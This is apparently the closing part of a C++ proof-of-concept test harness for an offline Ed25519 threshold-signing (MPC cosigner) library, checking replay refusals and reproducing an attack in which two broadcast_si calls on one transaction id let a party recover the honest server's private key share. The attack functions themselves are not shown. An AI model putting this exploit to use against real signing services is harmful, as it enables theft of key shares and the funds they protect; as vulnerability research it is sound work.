        CHECKD("A7 eddsa_offline_test.cpp:304  repeated eddsa_sign_offline on the same txid refused: store_signing_data for an existing txid",
            ran && all_threw(rp.sign_offline, cosigner_exception::INVALID_TRANSACTION), "%s", describe_all(rp.sign_offline).c_str());
        CHECKD("A7 eddsa_offline_test.cpp:334  repeated decommit_r refused: store_commitments for an existing txid",
            ran && all_threw(rp.decommit_r, cosigner_exception::INVALID_TRANSACTION), "%s", describe_all(rp.decommit_r).c_str());
        CHECKD("A7 eddsa_offline_test.cpp:346  repeated broadcast_r refused: load_commitments for a deleted txid",
            ran && all_threw(rp.broadcast_r, cosigner_exception::INVALID_TRANSACTION), "%s", describe_all(rp.broadcast_r).c_str());
        CHECKD("A7 eddsa_offline_test.cpp:354  repeated client eddsa_sign_offline refused: the client's own nonce slot was consumed",
            ran && !rp.client_sign.ok && rp.client_sign.code == cosigner_exception::INVALID_PRESIGNING_INDEX, "%s", describe(rp.client_sign).c_str());
        CHECKD("A7 eddsa_offline_test.cpp:368  repeated broadcast_si refused: the presigning slot was consumed",
            ran && all_threw(rp.broadcast_si, cosigner_exception::INVALID_PRESIGNING_INDEX), "%s", describe_all(rp.broadcast_si).c_str());
        CHECKD("A7 eddsa_offline_test.cpp:390  repeated get_eddsa_signature refused: the session was deleted on completion",
            ran && all_threw(rp.get_signature, cosigner_exception::INVALID_TRANSACTION), "%s", describe_all(rp.get_signature).c_str());
        CHECK("A7 together with L258 (A5) that is every replay assertion of the bundled test, and the honest session still completed (A2)",
            ran && all_threw(rp.sign_offline, cosigner_exception::INVALID_TRANSACTION) && all_threw(rp.decommit_r, cosigner_exception::INVALID_TRANSACTION) &&
                all_threw(rp.broadcast_r, cosigner_exception::INVALID_TRANSACTION) && !rp.client_sign.ok &&
                all_threw(rp.broadcast_si, cosigner_exception::INVALID_PRESIGNING_INDEX) && all_threw(rp.get_signature, cosigner_exception::INVALID_TRANSACTION));
        {
            // The client refreshes its own nonce at index 0, but no batch reaches the servers.
            std::vector<eddsa_commitment> commitments;
            const bool refreshed = client_preprocess(*w3.client, ids, c.key_id, "f16-a3", 0, commitments).ok;
            session s;
            std::vector<eddsa_signature> partial;
            const bool reached = refreshed && start_session(servers, c, "f16-a3", 0, s).ok && client_sign(*w3.client, servers, c, "f16-a3", 0, s.server_Rs, partial).ok;
            std::vector<eddsa_signature> sigs;
            std::set<uint64_t> to;
            bool final = false;
            const call_result r0 = reached ? server_broadcast_si(*servers[0], "f16-a3", partial, sigs, to, final) : call_result();
            const call_result r1 = reached ? server_broadcast_si(*servers[1], "f16-a3", partial, sigs, to, final) : call_result();
            CHECKD("A3 slot 0 was consumed by A2: both servers refuse to sign at index 0 again",
                reached && !r0.ok && !r1.ok && r0.code == cosigner_exception::INVALID_PRESIGNING_INDEX && r1.code == cosigner_exception::INVALID_PRESIGNING_INDEX,
                "server 11 %s, server 12 %s", describe(r0).c_str(), describe(r1).c_str());
        }
        const normal_outcome n4 = normal_session(w3, c, "f16-a4", true);
        CHECKD("A4 a new ordinary batch refills slot 0 and the next session verifies (pool replenishment)",
            n4.session_start.ok && n4.client.ok && all_ok(n4.si) && all_ok(n4.get) && n4.verified, "verified = %d", (int)n4.verified);
        {
            std::vector<eddsa_commitment> commitments;
            const call_result c1 = client_preprocess(*w3.client, ids, c.key_id, "f16-a5", 1, commitments);
            const call_result d0 = c1.ok ? deliver_batch(*servers[0], ids, c.key_id, "f16-a5", 1, commitments) : call_result();
            const call_result d1 = c1.ok ? deliver_batch(*servers[1], ids, c.key_id, "f16-a5", 1, commitments) : call_result();
            const call_result c2 = d1.ok ? client_preprocess(*w3.client, ids, c.key_id, "f16-a5-again", 1, commitments) : call_result();
            const call_result e0 = c2.ok ? deliver_batch(*servers[0], ids, c.key_id, "f16-a5-again", 1, commitments) : call_result();
            const call_result e1 = c2.ok ? deliver_batch(*servers[1], ids, c.key_id, "f16-a5-again", 1, commitments) : call_result();
            CHECKD("A5 a batch over a LIVE slot (index 1, never consumed) is rejected by both servers -- the assertion at eddsa_offline_test.cpp:258",
                d0.ok && d1.ok && !e0.ok && !e1.ok && e0.code == cosigner_exception::INVALID_TRANSACTION && e1.code == cosigner_exception::INVALID_TRANSACTION,
                "server 11 %s, server 12 %s", describe(e0).c_str(), describe(e1).c_str());
        }
        CHECKD("A6 neither store ever served one commitment twice",
            servers[0]->spool.values_served_twice == 0 && servers[1]->spool.values_served_twice == 0, "%zu and %zu repeats",
            servers[0]->spool.values_served_twice, servers[1]->spool.values_served_twice);
    }

    // ------------------------------------------------------------ B / C
    header("B. The attack: two broadcast_si calls on one txid (stock client, stock servers)");
    attack_config(w3, 0, false, {44, 501, 0, 0, 0}, "B1 honest server 11 (smallest id), SHA-512, path m/44/501/0/0/0", true);
    attack_config(w3, 1, false, {44, 501, 0, 0, 0}, "B2 honest server 12 (not the smallest id), SHA-512, path m/44/501/0/0/0", false);
    attack_config(w3, 0, true, {44, 501, 0, 0, 0}, "B3 honest server 11, Keccak", false);
    attack_config(w3, 1, true, {44, 501, 0, 0, 0}, "B4 honest server 12, Keccak", false);
    attack_config(w3, 0, false, {}, "B5 honest server 11, SHA-512, empty path (the master key itself)", false);
    attack_n4();

    // ------------------------------------------------------------ E
    header("E. Three attack sessions in a row on the same key (honest server 11)");
    {
        int reproduced = 0;
        elliptic_curve_scalar oracle{};
        w3.servers()[0]->keys.oracle_share(w3.key_id, oracle);
        const bn_ptr x_oracle = bn_be(oracle.data, 32);
        for (int i = 0; i < 3; ++i)
        {
            const attack_outcome a = run_attack(w3, 0, make_context(w3, false, {44, 501, 0, 0, (uint32_t)i}), "f16-e-" + std::to_string(i), refill_mode::client_and_honest);
            if (a.server1.ok && a.server2.ok && a.server1.lib_error_lines == 0 && a.server2.lib_error_lines == 0 && BN_cmp(a.x_recovered.get(), x_oracle.get()) == 0)
                ++reproduced;
        }
        CHECKD("3 of 3 sessions recover the share again, 0 exceptions on the honest server", reproduced == 3, "%d of 3", reproduced);
    }

    // ------------------------------------------------------------ D
    controls(w3);

    printf("\n==============================================================================\n");
    printf(" %d assertions, %d failed; attacks reproduced: %d\n", g_checks, g_failed, g_attacks_reproduced);
    if (g_attacks_reproduced == 0)
        printf(" no attack reproduced: this library already refuses a second broadcast_si on one txid\n");
    else
        printf(" the honest server's Ed25519 share was recovered from two broadcast_si calls, 0 aborts,\n"
               " with a presigning store that accepts a new batch for an existing pool\n");
    return g_failed == 0 ? 0 : 1;
}
